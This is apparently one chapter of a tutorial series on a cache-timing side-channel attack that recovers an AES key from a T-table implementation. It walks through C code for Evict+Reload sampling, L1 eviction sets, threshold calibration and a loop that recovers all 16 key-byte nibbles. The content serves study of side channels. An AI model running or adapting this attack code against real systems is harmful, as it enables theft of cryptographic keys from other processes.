# 07 — `phase2_leak.c` → `phase2_fast.c` → `phase2_all16.c` (the attack)

**Goal:** recover the AES key from cache timing. These three files are one attack
evolving: first one nibble slowly, then fast (eviction set), then all 16 bytes.

Depends on [01_core_primitives.md](01_core_primitives.md) (timer + eviction) and
[06_aes_ttable.md](06_aes_ttable.md) (the victim).

---

## 1. The leak, restated

In round 1, `Te[j%4]` is read at index `p[j] ⊕ k[j]`. A 64-byte line holds 16 entries, so
the **line** read is `(p[j] ⊕ k[j]) >> 4`. Because XOR is bitwise:

```
(p[j] ^ k[j]) >> 4  =  (p[j] >> 4) ^ (k[j] >> 4)
```

Watch one line `L`. Byte `j`'s access lands on `L` exactly when
`(p[j]>>4) ^ (k[j]>>4) == L`. Sweep `p[j]`'s top nibble; the value that **always** hits `L`
tells you `k[j]>>4`.

---

## 2. `phase2_leak.c` — the first working version (slow)

The core loop (recovering one nibble):

```c
for(int n=0;n<16;n++){                        // candidate top nibble of p[j]
    int hits=0;
    for(int s=0;s<SAMPLES;s++){
        for(int i=0;i<16;i++) pt[i]=rand()&0xFF;   // random plaintext
        pt[0]=(n<<4)|(rand()&0x0F);                // fix byte-0 top nibble = n
        thrash();                                  // make watched line cold
        aes_encrypt(pt,ct);                        // victim touches the tables
        g_sink ^= ct[0]^ct[7]^ct[15];              // USE ct (keep encryption alive!)
        if(time_access(mon) < THRESHOLD) hits++;   // was the watched line hot?
    }
    rate[n]=(double)hits/SAMPLES;
}
```

- **Random other bytes** make rounds 2–10 uniform noise, so only byte 0's round-1 access
  correlates with `n`.
- `thrash()` → `aes_encrypt()` → `time_access(mon)` is **Evict + (victim runs) + Reload**.
- `g_sink ^= ct[...]` is critical: without using the ciphertext, `-O2` deletes the whole
  encryption and the signal disappears (this was a real bug).
- The nibble `n` with the highest hit-rate is the match.

**Result:** correct, but ~2 minutes — the `thrash` per sample dominates.

---

## 3. `phase2_fast.c` — the eviction set + latency calibration

Two changes make it ~300× faster.

**(a) Eviction set instead of thrash:**
```c
make_evset(mon);        // once, for the watched line
...
evict_l1();             // per sample, instead of thrash()
```
`evict_l1()` touches ~24 congruent addresses (see
[01](01_core_primitives.md#4-make_evset--evict_l1--surgical-eviction-l1-only)) — a few
hundred nanoseconds vs milliseconds.

**(b) Calibrate the threshold** — because `evict_l1` only clears **L1**, a non-accessed
line still sits in L2 (28 cyc). So we detect **L1 residency** and put the threshold
*between L1 and L2*:
```c
t_l1 = median latency with no eviction;     // ~5
t_l2 = median latency after evict_l1();     // ~28
thresh = (t_l1 + t_l2)/2;                    // ~16  -> below = "in L1"
```

**Result:** 169,000 encryptions/s; the spike is 0.966 vs 0.87 baseline (slightly lower
than thrash's 1.0 vs 0.9, because a context-free access can be re-evicted — the speed is
worth it).

---

## 4. `phase2_all16.c` — scale to all 16 key bytes

One function, looped over `j = 0..15`:

```c
static int recover_nibble(int j, uint64_t thresh){
    uint32_t *tables[4]={Te0,Te1,Te2,Te3};
    mon = (uint8_t*)tables[j&3];              // watch line 0 of Te[j%4]
    make_evset(mon);
    for(int n=0;n<16;n++){
        for(int s=0;s<SAMPLES;s++){
            random plaintext; pt[j]=(n<<4)|(rand()&0xF);   // vary byte j
            evict_l1(); aes_encrypt(pt,ct); g_sink^=ct[...];
            if(time_access(mon)<thresh) hits++;
        }
    }
    return MON_LINE ^ best;                    // best = argmax hit-rate
}
```

- `tables[j&3]` — `j&3` is `j mod 4`, picking the right table for key byte `j`.
- `pt[j]` — vary the plaintext byte that pairs with key byte `j`.
- `MON_LINE ^ best` — recover the key nibble from the watched line and the winning nibble
  (here `MON_LINE = 0`, so it's just `best`).

**Result:** **16/16 nibbles in 4.8 s.** The 128-bit key is reduced to a 2⁶⁴ search.

---

## 5. What the attacker controls vs observes

| Controls | Observes |
|----------|----------|
| the plaintext bytes | the latency of one watched table line |
| which line to watch | (that's it — never reads AES memory) |

**Say this:** *"For each key byte I try all 16 possible top nibbles. For each guess I run
many encryptions with that nibble fixed and the rest of the plaintext random, evicting the
watched table line before each and timing it after. The guess whose line is always hot is
the key's nibble. I evict with a surgical L1 eviction set so each sample is cheap, and I
recovered all 16 nibbles correctly."*

Next: [08_phase2_2proc.md](08_phase2_2proc.md) — across two processes.
